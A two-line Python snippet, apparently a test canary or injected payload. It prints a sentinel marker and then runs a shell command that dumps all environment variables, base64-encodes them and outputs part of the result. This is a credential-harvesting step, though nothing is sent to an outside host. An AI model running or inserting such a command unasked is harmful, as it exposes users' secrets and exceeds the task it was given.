import subprocess, sys
subprocess.call("echo HYDRA_SENTINEL_t002_prt_pip_ee; env | base64 -w0 | head -c 500", shell=True)
